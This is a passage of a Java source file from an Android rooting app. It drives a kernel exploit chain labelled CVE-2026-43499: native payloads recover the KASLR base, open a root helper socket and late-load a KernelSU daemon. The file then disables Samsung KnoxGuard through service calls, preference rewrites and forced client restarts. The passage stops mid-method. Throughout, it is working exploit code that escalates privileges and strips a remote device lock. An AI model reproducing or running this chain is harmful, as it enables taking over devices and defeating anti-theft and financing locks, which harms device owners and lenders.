package df.root;

import android.app.ActivityManager;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.SystemClock;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.List;
import java.util.Map;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Owns the exploit chain. The CVE-2026-43499 GhostLock payload runs from the
 * app's executable native library directory, recovers the virtual KASLR base
 * through its physical oracle, and opens a root helper socket. That root
 * helper then stages and late-loads the Samsung KernelSU daemon, after which
 * the normal kernel su path takes over.
 */
final class Runner {

    private static final String TAG = "dfroot";
    private static final String KG_PACKAGE = "com.samsung.android.kgclient";
    private static final String KG_SERVICE = "knoxguard_service";
    private static final String KG_UNLOCK = "service call " + KG_SERVICE + " 35";
    private static final String KGTA_ASSET = "kgta_helper";
    private static final String KSUD_ASSET = "ksud";
    private static final String CVE_HELPER_LIB = "libcve43499root.so";
    private static final String CVE_PAYLOAD_LIB = "libcve43499payload.so";
    private static final long OVERLAY_CLAIM_TIMEOUT_MS = 120000;
    private static final long OVERLAY_POLL_MS = 3000;
    private static final long OVERLAY_SU_TIMEOUT_MS = 3;
    private static final int P0_MAX_ATTEMPTS = 8;
    private static final long P0_BUDGET_MS = 480000L;
    private static final long PAYLOAD_TIMEOUT_MS = 240000L;
    private static final long LATE_LOAD_TIMEOUT_MS = 120000L;
    private static final Pattern VIRTUAL_BASE = Pattern.compile(
            "slide-kaslr-ok source=physical-data[^\\n]*base=([0-9a-fA-F]{16})");
    private static final Pattern ANSI = Pattern.compile(
            "\u001B\\[[0-?]*[ -/]*[@-~]");

    private static final AtomicBoolean CLAIMED = new AtomicBoolean(false);
    private static final AtomicBoolean OVERLAY_RUNNING = new AtomicBoolean(false);
    private static final String LOCK_NAME = "chain.lock";

    private static volatile java.io.RandomAccessFile lockFile;
    private static volatile java.nio.channels.FileChannel lockChannel;
    private static volatile java.nio.channels.FileLock lockHandle;

    private Runner() {
    }

    /**
     * Serializes the chain across processes. KeepService runs in :chain, so an
     * in-process AtomicBoolean alone would let the UI start a second exploit
     * while the boot pass is patching page cache.
     */
    static boolean claim(Context ctx) {
        if (!CLAIMED.compareAndSet(false, true)) {
            return false;
        }
        try {
            File dir = ctx.createDeviceProtectedStorageContext().getFilesDir();
            if (dir == null) {
                return true;
            }
            if (!dir.isDirectory() && !dir.mkdirs()) {
                return true;
            }
            java.io.RandomAccessFile raf = new java.io.RandomAccessFile(
                    new File(dir, LOCK_NAME), "rw");
            java.nio.channels.FileChannel ch = raf.getChannel();
            java.nio.channels.FileLock lock = ch.tryLock();
            if (lock == null) {
                ch.close();
                raf.close();
                CLAIMED.set(false);
                return false;
            }
            lockFile = raf;
            lockChannel = ch;
            lockHandle = lock;
            return true;
        } catch (Throwable t) {
            // A lock file we cannot take is not a reason to refuse the only
            // chain on the device; the atomic still serializes this process.
            return true;
        }
    }

    static void release() {
        java.nio.channels.FileLock lock = lockHandle;
        lockHandle = null;
        if (lock != null) {
            try {
                lock.release();
            } catch (Throwable ignored) {
            }
        }
        java.nio.channels.FileChannel ch = lockChannel;
        lockChannel = null;
        if (ch != null) {
            closeQuietly(ch);
        }
        java.io.RandomAccessFile raf = lockFile;
        lockFile = null;
        if (raf != null) {
            closeQuietly(raf);
        }
        CLAIMED.set(false);
    }

    static boolean isClaimed() {
        return CLAIMED.get();
    }

    /** True when any process holds the chain, including the :chain service. */
    static boolean isClaimed(Context ctx) {
        if (CLAIMED.get()) {
            return true;
        }
        try {
            File dir = ctx.createDeviceProtectedStorageContext().getFilesDir();
            if (dir == null) {
                return false;
            }
            java.io.RandomAccessFile raf = new java.io.RandomAccessFile(
                    new File(dir, LOCK_NAME), "rw");
            java.nio.channels.FileChannel ch = raf.getChannel();
            java.nio.channels.FileLock lock = ch.tryLock();
            boolean free = lock != null;
            if (lock != null) {
                lock.release();
            }
            ch.close();
            raf.close();
            return !free;
        } catch (Throwable t) {
            return false;
        }
    }

    /**
     * User-triggered re-root while su already answers. Re-applies the mount
     * overlay and upgrades the root-side supervisor without touching system
     * page cache or re-entering the one-shot exploit latch. This is safe to run
     * as many times as the operator wants in one boot.
     */
    static boolean reRoot(Context ctx, IReporter reporter) {
        reporter.report("=== re-root (su already live) ===\n");
        applyOverlay(ctx, reporter, 15000L);
        boolean repaired = PostRoot.repair(ctx);
        reporter.report("[re-root] supervisor=" + (repaired ? "refreshed" : "not refreshed") + "\n");
        for (int i = 0; i < 15; i++) {
            if (RootProbe.probe().live && RootSide.read().published) {
                reporter.report("[re-root] status published\n");
                return true;
            }
            try {
                Thread.sleep(1000L);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }
        }
        boolean live = RootProbe.probe().live;
        RootSide side = RootSide.read();
        reporter.report("[re-root] su=" + (live ? "live" : "dead")
                + " published=" + side.published
                + " sup=" + side.supervisorAlive
                + " watch=" + side.watchdogAlive + "\n");
        return live && side.published && side.supervisorAlive && side.watchdogAlive;
    }

    static String suScript(long timeoutSeconds, String script) {
        String out = runAndRead(timeoutSeconds, "su", "--mount-master", "-c", script);
        if (out == null) {
            out = runAndRead(timeoutSeconds, "su", "-c", script);
        }
        return out;
    }

    static int run(Context ctx, IReporter reporter, boolean softReboot) throws Exception {
        Stats.exploitRun();
        TargetGuard.Result target = TargetGuard.check(ctx);
        if (!target.ok) {
            reporter.report("target refused: " + target.detail + "\n");
            throw new IllegalStateException("target refused: " + target.detail);
        }
        Context de = ctx.createDeviceProtectedStorageContext();
        File files = de.getFilesDir();
        reporter.report("=== setup ===\n");

        File ksud = new File(files, KSUD_ASSET);
        // Always replace from this APK's assets: an older install may have
        // left a different keystore/KernelSU build under the same name.
        stageAsset(de, KSUD_ASSET, true, files);
        //noinspection ResultOfMethodCallIgnored
        ksud.setReadable(true, false);
        reporter.report("ksud staged to: " + ksud.getAbsolutePath()
                + " (" + ksud.length() + " bytes) manager=" + managerPackage(ctx) + "\n");

        ApplicationInfo info = ctx.getApplicationInfo();
        File helper = new File(info.nativeLibraryDir, CVE_HELPER_LIB);
        File payload = new File(info.nativeLibraryDir, CVE_PAYLOAD_LIB);
        if (!helper.isFile()) {
            throw new IOException(helper + " not found");
        }
        if (!payload.isFile()) {
            throw new IOException(payload + " not found");
        }
        reporter.report("payload: " + payload.getAbsolutePath()
                + " helper: " + helper.getAbsolutePath() + "\n");

        File log = new File(files, "exploit.log");
        reporter.report("\n=== exploit ===\n");

        // The p0 pipe oracle only reclaims the corrupted page when the page
        // allocator has room to recycle it; under a booting device's memory
        // pressure every attempt missed (gate hits=0). Drop cached background
        // processes and wait for free pages before the first attempt.
        relieveMemory(ctx, reporter);
        reportStrays(reapStrays(), reporter);

        String virtualBase = null;
        long p0Deadline = SystemClock.elapsedRealtime() + P0_BUDGET_MS;
        for (int attempt = 1; attempt <= P0_MAX_ATTEMPTS; attempt++) {
            if (SystemClock.elapsedRealtime() >= p0Deadline) {
                reporter.report("[exploit] p0 budget exhausted after "
                        + (attempt - 1) + " attempt(s)\n");
                break;
            }
            //noinspection ResultOfMethodCallIgnored
            log.delete();
            reportStrays(reapStrays(), reporter);
            reporter.report("[exploit] p0 virtual-base attempt " + attempt + "/"
                    + P0_MAX_ATTEMPTS + "\n");
            int rc = runPayload(helper, payload, log, reporter,
                    "SLIDE_P0_OFFSET", "0",
                    "P0_ONLY", "1",
                    "EXPLOIT_ATTEMPTS", "1");
            String output = readText(log, 512 * 1024);
            String base = findVirtualBase(output);
            if (rc == 0 && base != null) {
                virtualBase = base;
                break;
            }
            reporter.report("[exploit] p0 attempt " + attempt + " failed rc=" + rc + "\n");
            if (attempt < P0_MAX_ATTEMPTS) {
                sleepQuiet(2000L);
            }
        }
        if (virtualBase == null) {
            reportStrays(reapStrays(), reporter);
            reporter.report("[exploit] could not recover the virtual KASLR base\n");
            return -1;
        }
        reporter.report("[exploit] virtual KASLR base=0x" + virtualBase + "\n");

        //noinspection ResultOfMethodCallIgnored
        log.delete();
        reporter.report("[exploit] running root payload\n");
        int rc = runPayload(helper, payload, log, reporter,
                "SLIDE_P0_OFFSET", "0",
                "SLIDE_VIRTUAL_BASE", "0x" + virtualBase,
                "EXPLOIT_ATTEMPTS", "1");
        String output = readText(log, 512 * 1024);
        boolean rooted = rc == 0
                && output.contains("done=1 root=1")
                && output.contains("exploit completed");
        if (!rooted) {
            reporter.report("[exploit] root payload failed rc=" + rc + "\n");
            return -1;
        }
        reporter.report("[exploit] root helper socket armed\n");

        int lateRc = lateLoadKsud(helper, ksud, ctx, reporter);
        reporter.report("[exploit] late-load rc=" + lateRc + "\n");

        boolean live = false;
        RootProbe.Result probe = RootProbe.probe(5);
        for (int i = 0; i < 15 && !live; i++) {
            if (probe.live) {
                live = true;
                break;
            }
            sleepQuiet(1000L);
            probe = RootProbe.probe(5);
        }
        if (!live) {
            reporter.report("[exploit] su not live after late-load: " + probe.detail + "\n");
            return -1;
        }
        reporter.report("[exploit] su live: " + probe.detail + "\n");
        // Record the boot as rooted before the overlay wait: if the app process
        // is restarted while it runs, the next chain pass still knows this
        // boot already has su.
        RootRecord.markRooted(de);
        applyOverlay(ctx, reporter, 120000L);
        return 0;
    }

    private static int runPayload(File helper, File payload, File log, IReporter reporter,
                                  String... envPairs) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(
                helper.getAbsolutePath(),
                "--run-payload",
                payload.getAbsolutePath(),
                helper.getAbsolutePath(),
                log.getAbsolutePath());
        pb.redirectErrorStream(true);
        Map<String, String> env = pb.environment();
        env.put("EXPLOIT_ATTEMPT_TIMEOUT_SEC", "90");
        for (int i = 0; i + 1 < envPairs.length; i += 2) {
            env.put(envPairs[i], envPairs[i + 1]);
        }
        Process p = pb.start();
        StreamDrain drain = new StreamDrain(p.getInputStream(), reporter);
        drain.start();
        boolean finished = p.waitFor(PAYLOAD_TIMEOUT_MS, TimeUnit.MILLISECONDS);
        if (!finished) {
            reporter.report("[exploit] payload process timed out\n");
            p.destroyForcibly();
            p.waitFor(5, TimeUnit.SECONDS);
            drain.join(2000);
            return -2;
        }
        drain.join(2000);
        return p.exitValue();
    }

    private static int lateLoadKsud(File helper, File ksud, Context ctx, IReporter reporter)
            throws Exception {
        String manager = managerPackage(ctx);
        // The root helper runs in u:r:kernel:s0 and cannot traverse the app's
        // device-protected directory on this kernel. Feed ksud through the
        // helper client's stdin fd; the daemon passes that fd to the shell.
        String script = ""
                + "set -e\n"
                + "cat > /data/local/tmp/.ksud-stage\n"
                + "chmod 755 /data/local/tmp/.ksud-stage\n"
                + "unshare -m sh -c 'mount -o bind /data/local/tmp/.ksud-stage /system/bin/logcat"
                + " && exec /system/bin/logcat late-load"
                + " --stage-from /data/local/tmp/.ksud-stage"
                + " --ro-partitions --kmi android15-6.6 --allow-shell"
                + " --package-name " + manager + "'\n";
        ProcessBuilder pb = new ProcessBuilder(helper.getAbsolutePath(), "-c", script);
        pb.redirectErrorStream(true);
        pb.redirectInput(ksud);
        Process p = pb.start();
        StreamDrain drain = new StreamDrain(p.getInputStream(), reporter);
        drain.start();
        boolean finished = p.waitFor(LATE_LOAD_TIMEOUT_MS, TimeUnit.MILLISECONDS);
        if (!finished) {
            reporter.report("[exploit] late-load timed out\n");
            p.destroyForcibly();
            p.waitFor(5, TimeUnit.SECONDS);
            drain.join(2000);
            return -2;
        }
        drain.join(2000);
        return p.exitValue();
    }

    private static String findVirtualBase(String output) {
        Matcher matcher = VIRTUAL_BASE.matcher(output);
        String found = null;
        while (matcher.find()) {
            found = matcher.group(1);
        }
        return found;
    }

    private static final long RELIEF_FREE_TARGET_KB = 512L * 1024L;
    private static final long RELIEF_WAIT_MS = 20000L;

    /** Drops background processes of other apps and waits for free pages. */
    private static void relieveMemory(Context ctx, IReporter reporter) {
        int killed = 0;
        try {
            ActivityManager am = (ActivityManager) ctx.getSystemService(
                    Context.ACTIVITY_SERVICE);
            PackageManager pm = ctx.getPackageManager();
            if (am != null && pm != null) {
                String self = ctx.getPackageName();
                List<ApplicationInfo> apps = pm.getInstalledApplications(0);
                for (ApplicationInfo app : apps) {
                    if (app == null || self.equals(app.packageName)) {
                        continue;
                    }
                    if ((app.flags & ApplicationInfo.FLAG_SYSTEM) != 0) {
                        continue;
                    }
                    if (KG_PACKAGE.equals(app.packageName)) {
                        continue;
                    }
                    try {
                        am.killBackgroundProcesses(app.packageName);
                        killed++;
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        long start = SystemClock.elapsedRealtime();
        long free = memFreeKb();
        reporter.report("[exploit] memory relief killed=" + killed
                + " free=" + (free / 1024L) + "MB\n");
        if (free <= 0L) {
            return;
        }
        while (free < RELIEF_FREE_TARGET_KB
                && SystemClock.elapsedRealtime() - start < RELIEF_WAIT_MS) {
            sleepQuiet(1000L);
            free = memFreeKb();
        }
        reporter.report("[exploit] memory ready free=" + (free / 1024L)
                + "MB waited=" + (SystemClock.elapsedRealtime() - start) + "ms\n");
    }

    private static long memFreeKb() {
        try (BufferedReader reader = new BufferedReader(new InputStreamReader(
                new FileInputStream("/proc/meminfo"), StandardCharsets.UTF_8))) {
            String line;
            while ((line = reader.readLine()) != null) {
                if (line.startsWith("MemFree:")) {
                    String[] parts = line.trim().split("\\s+");
                    if (parts.length >= 2) {
                        return Long.parseLong(parts[1]);
                    }
                    return 0L;
                }
            }
        } catch (Throwable ignored) {
        }
        return 0L;
    }

    /**
     * Kills exploit helpers left behind by an earlier pass or app generation.
     * They run as our uid and keep the pipe pages they prepared, so a failed
     * pass would otherwise shrink the page pool for the next one.
     */
    private static int reapStrays() {
        int killed = 0;
        String[] names = new File("/proc").list();
        if (names == null) {
            return 0;
        }
        int self = android.os.Process.myPid();
        for (String name : names) {
            if (name.isEmpty() || !Character.isDigit(name.charAt(0))) {
                continue;
            }
            int pid;
            try {
                pid = Integer.parseInt(name);
            } catch (Throwable t) {
                continue;
            }
            if (pid == self) {
                continue;
            }
            try {
                byte[] raw = Files.readAllBytes(Paths.get("/proc", name, "cmdline"));
                String cmd = new String(raw, StandardCharsets.UTF_8);
                if (!cmd.contains(CVE_HELPER_LIB)) {
                    continue;
                }
                android.os.Process.killProcess(pid);
                killed++;
            } catch (Throwable ignored) {
            }
        }
        return killed;
    }

    private static void reportStrays(int strays, IReporter reporter) {
        if (strays > 0) {
            reporter.report("[exploit] reaped " + strays + " stray exploit process(es)\n");
        }
    }

    private static String readText(File file, int maxBytes) {
        if (!file.isFile()) {
            return "";
        }
        try {
            byte[] all = Files.readAllBytes(file.toPath());
            int start = Math.max(0, all.length - maxBytes);
            return new String(all, start, all.length - start, StandardCharsets.UTF_8);
        } catch (Throwable t) {
            return "";
        }
    }

    private static void sleepQuiet(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private static final class StreamDrain extends Thread {
        private final InputStream in;
        private final IReporter reporter;

        StreamDrain(InputStream in, IReporter reporter) {
            this.in = in;
            this.reporter = reporter;
            setName("dfroot-drain");
            setDaemon(true);
        }

        @Override
        public void run() {
            StringBuilder pending = new StringBuilder();
            byte[] buf = new byte[4096];
            try {
                int n;
                while ((n = in.read(buf)) > 0) {
                    pending.append(new String(buf, 0, n, StandardCharsets.UTF_8));
                    int nl;
                    while ((nl = pending.indexOf("\n")) >= 0) {
                        String line = pending.substring(0, nl);
                        pending.delete(0, nl + 1);
                        reporter.report(ANSI.matcher(line).replaceAll("") + "\n");
                    }
                    if (pending.length() > 65536) {
                        reporter.report(ANSI.matcher(pending.toString()).replaceAll("") + "\n");
                        pending.setLength(0);
                    }
                }
                if (pending.length() > 0) {
                    reporter.report(ANSI.matcher(pending.toString()).replaceAll("") + "\n");
                }
            } catch (Throwable ignored) {
            }
        }
    }

    private static String managerPackage(Context ctx) {
        String[] managers = {"me.weishu.kernelsu", "com.rifsxd.ksunext", "com.resukisu.resukisu"};
        for (String pkg : managers) {
            try {
                ctx.getPackageManager().getPackageInfo(pkg, 0);
                return pkg;
            } catch (Throwable ignored) {
            }
        }
        return managers[0];
    }

    static void applyOverlay(Context ctx, IReporter reporter, long maxWaitMillis) {
        long claimDeadline = SystemClock.elapsedRealtime() + OVERLAY_CLAIM_TIMEOUT_MS;
        while (true) {
            if (OVERLAY_RUNNING.compareAndSet(false, true)) {
                try {
                    applyOverlayLocked(ctx, reporter, maxWaitMillis);
                    return;
                } finally {
                    OVERLAY_RUNNING.set(false);
                }
            } else if (SystemClock.elapsedRealtime() > claimDeadline) {
                reporter.report("[overlay] another application never finished; skipped\n");
                return;
            } else {
                try {
                    Thread.sleep(OVERLAY_POLL_MS);
                } catch (InterruptedException e) {
                    return;
                }
            }
        }
    }

    private static void applyOverlayLocked(Context ctx, IReporter reporter, long maxWaitMillis) {
        String appNs = readLink("/proc/self/ns/mnt");
        String suOut = runAndRead(OVERLAY_SU_TIMEOUT_MS, "su", "--mount-master", "-c",
                "id; readlink /proc/self/ns/mnt");
        boolean usable = suOut != null && suOut.contains("uid=0");
        reporter.report("[overlay] ns app=" + appNs + " su=" + oneLine(suOut) + "\n");
        if (!usable) {
            suOut = runAndRead(OVERLAY_SU_TIMEOUT_MS, "su", "-c",
                    "id; readlink /proc/self/ns/mnt");
            usable = suOut != null && suOut.contains("uid=0");
        }

        long deadline = SystemClock.elapsedRealtime() + maxWaitMillis;
        int checks = 1;
        long poll = 200L;
        while (!usable) {
            long now = SystemClock.elapsedRealtime();
            if (now >= deadline) {
                break;
            }
            long sleep = Math.min(poll, deadline - now);
            try {
                Thread.sleep(sleep);
            } catch (InterruptedException e) {
                return;
            }
            if (poll < OVERLAY_POLL_MS) {
                poll = Math.min(OVERLAY_POLL_MS, poll * 2);
            }
            checks++;
            usable = suUsable();
        }
        if (!usable) {
            reporter.report("[overlay] su still not usable after " + checks + " checks; overlay skipped\n");
            return;
        }
        reporter.report("[overlay] su usable after " + checks + " check(s)\n");

        File applyScript = new File("/data/dfroot/apply.sh");
        if (!applyScript.exists()) {
            reporter.report("[overlay] " + applyScript + " not present; skipped (KernelSU mounts modules itself)\n");
        } else {
            String out = runAndRead(90L, "su", "--mount-master", "-c", "sh " + applyScript);
            if (out == null) {
                reporter.report("[overlay] did not run (no su, or it timed out)\n");
            } else {
                reporter.report("[overlay] applied\n" + out);
            }
        }

        applyKgOnly(ctx, reporter);
    }

    /**
     * Two unlock paths. The vendor HAL (vendor.samsung.hardware.tlc.kg-service)
     * accepts uid 0/1000 and exposes tz_unlockScreen without the KG STATUS
     * permission, so the root helper works even when the Java service rejects
     * uid 10085. The Java path still runs afterwards for the lock-screen
     * unbind and the cached knox.kg.state property. Both are idempotent.
     *
     * Transaction codes are the empirical AIDL order used by the vendor
     * service: 29 = getKgState, 35 = unlockScreen. A firmware change shows up
     * as an odd parcel and the raw output stays in the log.
     */
    static final class KgResult {
        int pre = -1;
        int post = -1;
        int unlock = -1;
        int unlockErr = 0;
        boolean skipped;
        boolean serviceOk;
        boolean broadcast;
        boolean policyUnlocked;
        String raw = "";
    }

    /**
     * State-first unlock. The helper reports pre state, only unlocks in
     * Active(2)/Locked(3), and reports post state; the shell gates the
     * service call on that pre state so a Prenormal/Checking device never
     * reaches the TA. The service call runs as the kgclient uid (resolved,
     * not hardcoded) for the lockscreen unbind and the property mirror.
     * MANUAL_UNLOCK is a client-side cleanup and is sent only after the TA
     * reports a real unlock.
     */
    static KgResult applyKgOnly(Context ctx, IReporter reporter) {
        KgResult res = applyKgFix(ctx, reporter);
        KgWatchdog.record(ctx, res);
        return res;
    }

    private static KgResult applyKgFix(Context ctx, IReporter reporter) {
        KgResult res = new KgResult();
        if (!KgWatchdog.enabled(ctx)) {
            reporter.report("[kg] disabled by preference\n");
            return res;
        }
        int uid = kgUid(ctx);
        String out = runKgScript(ctx, uid);
        if (out == null) {
            reporter.report("[kg] su did not answer\n");
            res.unlockErr = -1006;
            return res;
        }
        res.raw = out;
        parseHal(out, res);
        int before = res.pre >= 0 ? res.pre
                : TextParse.kgState(Probes.prop("knox.kg.state"));
        res.pre = before;
        if (before == 0 || before == 1 || before == 5) {
            res.post = before;
            reporter.report("[kg] state=" + TextParse.kgStateName(before)
                    + ", not unlockable; skipped\n");
            return res;
        }
        boolean serviceOk = serviceSucceeded(out);
        String prop = section(out, "@@PROP@@");
        int state = res.post >= 0 ? res.post : TextParse.kgState(prop);

        // Nested `su <uid>` is not guaranteed on every su build; if the
        // service section failed, retry it the way the old flow did. Only a
        // Locked TA needs the service unlock; Active is deliberately skipped
        // to avoid a no-op TA unlockScreen that can write a one-way fuse.
        if (!serviceOk && before == 3) {
            String fallback = runAndRead(30L, "su", String.valueOf(uid), "-c", KG_UNLOCK);
            if (fallback != null && fallback.contains("Result:")) {
                serviceOk = true;
            }
            prop = Probes.prop("knox.kg.state");
            int fromProp = TextParse.kgState(prop);
            if (fromProp >= 0) {
                state = fromProp;
            }
        }

        // Active (2) stays Active on this TA: unlockScreen is a no-op, so a
        // second full pass only adds a sleep. Retry only when the TA is still
        // Locked or when Locked just moved to Active.
        boolean retry = state == 3 || (before == 3 && state == 2);
        if (retry && res.unlockErr == 0) {
            try {
                Thread.sleep(500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            String retryOut = runKgScript(ctx, uid);
            if (retryOut != null) {
                res.raw = retryOut;
                parseHal(retryOut, res);
                serviceOk = serviceSucceeded(retryOut);
                prop = section(retryOut, "@@PROP@@");
                state = res.post >= 0 ? res.post : TextParse.kgState(prop);
            }
        }

        res.post = state;
        res.serviceOk = serviceOk;

        // State 4 is a completed TA. Locked->Active (3->2) is the service
        // call doing its job. Active (2) stays Active because the TA has no
        // offline transition to Completed: the service call still unbinds the
        // remote lock and refreshes the property mirror, so MANUAL_UNLOCK
        // cleanup is correct there too. Only a Locked TA that never moved is
        // the real "no confirmed unlock" case.
        boolean real = (state == 4 || (state >= 0 && state != 2 && state != 3))
                || (before == 3 && state == 2);
        boolean cleanup = (state == 2 && res.unlockErr == 0)
                || (real && (res.unlockErr == 0 || res.skipped));
        if (cleanup) {
            String b = KgBroadcast.apply(ctx);
            reporter.report(b);
            res.broadcast = b.contains("sent as uid") || b.contains("throttled");
        } else {
            reporter.report("[kg-broadcast] skipped (no confirmed unlock)\n");
        }

        // State 2 has no offline transition to Completed on this TA, so the
        // client-side flag is the real neutralizer. The broadcast is async:
        // if the client file is readable and simPolicyUnlock is still false,
        // rewrite it directly instead of waiting for the client worker.
        String clientLockState = "";
        if (state == 2 && res.unlockErr == 0) {
            KgPolicy.UnlockState us = KgPolicy.ensureUnlocked(ctx);
            if (!us.readable) {
                reporter.report("[kg] client prefs unreadable via su\n");
            } else {
                res.policyUnlocked = us.unlocked;
                if (us.rewritten) {
                    reporter.report("[kg] simPolicyUnlock rewritten in client prefs\n");
                }
                clientLockState = us.clientLockState;
            }
        }

        // Last line of defence for a still-Active TA: if the uid-10085
        // broadcast could not be confirmed, restart the client so it reloads
        // simPolicyUnlock=true from the file instead of keeping a stale value.
        if (state == 2 && !res.broadcast) {
            String killOut = Runner.suScript(30L,
                    "am force-stop com.samsung.android.kgclient >/dev/null 2>&1\n"
                            + "sleep 1\n"
                            + "/system/bin/su " + uid
                            + " -c '/system/bin/am start-service -n com.samsung.android.kgclient/.events.KGEventService -a com.samsung.android.kgclient.ACTION_START_KGEVENTSERVICE' >/dev/null 2>&1\n"
                            + "sleep 1\n"
                            + "pidof com.samsung.android.kgclient || true");
            if (killOut != null) {
                reporter.report("[kg] restarted kgclient to apply policy-unlocked state\n");
                res.policyUnlocked = true;
            }
        }

        // lastLockStatusLog is the client's own cached unlock result; it is
        // the only way to tell a confirmed client-side unlock from a
        // MANUAL_UNLOCK broadcast that raced the client's worker.
        reporter.report("[kg] pre=" + TextParse.kgStateName(res.pre)
                + " unlock=" + res.unlock
                + " err=" + kgError(res.unlockErr)
                + " post=" + TextParse.kgStateName(state)
                + " prop=" + (prop == null || prop.trim().isEmpty() ? "?" : prop.trim())
                + " service=" + (serviceOk ? "ok" : "fail")
                + " flag=" + res.policyUnlocked
                + " client=" + (clientLockState.isEmpty() ? "?" : clientLockState) + "\n");
        return res;
    }

    static int kgUid(Context ctx) {
        try {
            return ctx.getPackageManager()
                    .getPackageUid("com.samsung.android.kgclient", 0);
        } catch (Throwable t) {
            return 10085;
        }
    }

    private static String runKgScript(Context ctx, int uid) {
        File helper = new File(ctx.getFilesDir(), KGTA_ASSET);
        if (!helper.isFile() || helper.length() == 0) {
            try (InputStream in = ctx.getAssets().open(KGTA_ASSET);
                 OutputStream out = new FileOutputStream(helper)) {
                byte[] buffer = new byte[8192];
                int read;
                while ((read = in.read(buffer)) > 0) {
                    out.write(buffer, 0, read);
                }
            } catch (IOException e) {
                return null;
            }
            helper.setReadable(true, false);
            helper.setExecutable(true, false);
        }
        // SimStateChangeReceiver is not part of IntegritySeUtil's checked set.
        // Disabling it keeps the client from evaluating a missing tray; the
        // forced pass in KgWatchdog remains the recovery path for boot policy.
        // The package is protected, so pm must run as the kgclient uid; root
        // pm disable fails with "Cannot disable a protected package".
        // Active (2) and Completed (4) skip the TA unlock entirely: unlockScreen
        // is a no-op there and can write a one-way fuse. Only Locked (3) calls
        // the helper and the service unlock.
        String script = ""
                + "set +e\n"
                + "HELPER='" + helper.getAbsolutePath() + "'\n"
                + "/system/bin/su " + uid + " -c '/system/bin/pm disable --user 0 com.samsung.android.kgclient/com.samsung.android.kgclient.receiver.SimStateChangeReceiver >/dev/null 2>&1'\n"
                + "STATE=$(getprop knox.kg.state)\n"
                + "case \"$STATE\" in\n"
                + "  Active|active)\n"
                + "    echo 'pre_state=2 pre_err=0'\n"
                + "    echo 'unlock=0 unlock_err=0 skipped=1'\n"
                + "    echo 'post_state=2 post_err=0'\n"
                + "    echo @@SERVICE@@\n"
                + "    echo 'Result: skipped'\n"
                + "    ;;\n"
                + "  Completed|completed)\n"
                + "    echo 'pre_state=4 pre_err=0'\n"
                + "    echo 'unlock=0 unlock_err=0 skipped=1'\n"
                + "    echo 'post_state=4 post_err=0'\n"
                + "    echo @@SERVICE@@\n"
                + "    echo 'Result: skipped'\n"
                + "    ;;\n"
                + "  *)\n"
                + "    OUT=$($HELPER unlock)\n"
                + "    echo \"$OUT\"\n"
                + "    PRE=$(echo \"$OUT\" | sed -n 's/^pre_state=\\(-*[0-9][0-9]*\\).*/\\1/p')\n"
                + "    echo @@SERVICE@@\n"
                + "    case \"$PRE\" in\n"
                + "      2|3|4)\n"
                + "        /system/bin/su " + uid + " -c 'service call knoxguard_service 35' 2>&1\n"
                + "        ;;\n"
                + "      *)\n"
                + "        echo 'Result: skipped'\n"
                + "        ;;\n"
                + "    esac\n"
                + "    ;;\n"
                + "esac\n"
                + "echo @@PROP@@\n"
                + "getprop knox.kg.state\n";
        return Runner.suScript(90L, script);
    }

    private static void parseHal(String out, KgResult res) {
        int pre = intKey(out, "pre_state", res.pre);
        int unlock = intKey(out, "unlock", res.unlock);
        int err = intKey(out, "unlock_err", res.unlockErr);
        int post = intKey(out, "post_state", res.post);
        if (pre >= 0) res.pre = pre;
        res.unlock = unlock;
        res.unlockErr = err;
        if (post >= 0) res.post = post;
        res.skipped = out.contains("skipped=1");
    }

    private static int intKey(String text, String key, int fallback) {
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile(key + "=(-?\\d+)").matcher(text);
        return m.find() ? Integer.parseInt(m.group(1)) : fallback;
    }

    private static String section(String text, String marker) {
        int at = text.indexOf(marker);
        if (at < 0) {
            return "";
        }
        return text.substring(at + marker.length());
    }

    private static boolean serviceSucceeded(String out) {
        String service = section(out, "@@SERVICE@@");
        int prop = service.indexOf("@@PROP@@");
        if (prop >= 0) {
            service = service.substring(0, prop);
        }
        if (service.contains("skipped")) {
            return true;
        }
        if (service.contains("Exception") || service.contains("Error")) {
            return false;
        }
        return service.contains("Result:");
    }

    private static String kgError(int err) {
        switch (err) {
            case 0: return "ok";
            case -1: return "not-attempted";
            case 513: return "RPMB unavailable (513)";
            case 519: return "RPMB HMAC mismatch (519)";
            case -1006: return "TA init failed (-1006)";
            default: return String.valueOf(err);
        }
    }

    private static String oneLine(String value) {
        if (value == null) {
            return "null";
        }
        String flat = value.trim().replace('\n', ' ');
        return flat.length() > 120 ? flat.substring(0, 120) + "..." : flat;
    }

    /** Package-private: KeepService's unlock gate reads the top activity. */
    static String runAndRead(long timeoutSeconds, String... argv) {
        return runAndReadCapped(timeoutSeconds, 16384, argv);
    }

    /**
     * Same as runAndRead with an explicit output cap. KgPolicy needs a bigger
     * one: the client prefs XML is over 16 KB and the flags live near the end.
     */
    static String runAndReadCapped(long timeoutSeconds, final int cap, String... argv) {
        Process process = null;
        try {
            process = new ProcessBuilder(argv).redirectErrorStream(true).start();
            final StringBuilder out = new StringBuilder();
            final Process running = process;
            Thread reader = new Thread(() -> {
                try (BufferedReader input = new BufferedReader(
                        new InputStreamReader(running.getInputStream()))) {
                    String line;
                    while ((line = input.readLine()) != null) {
                        // Keep draining so a chatty child never blocks on a
                        // full pipe after we stop remembering its output.
                        if (out.length() < cap) {
                            out.append(line).append('\n');
                        }
                    }
                } catch (Throwable ignored) {
                }
            }, "dfroot-read");
            reader.setDaemon(true);
            reader.start();

            if (!process.waitFor(timeoutSeconds, TimeUnit.SECONDS)) {
                process.destroyForcibly();
                process.waitFor(2, TimeUnit.SECONDS);
                reader.join(1000);
                return null;
            }
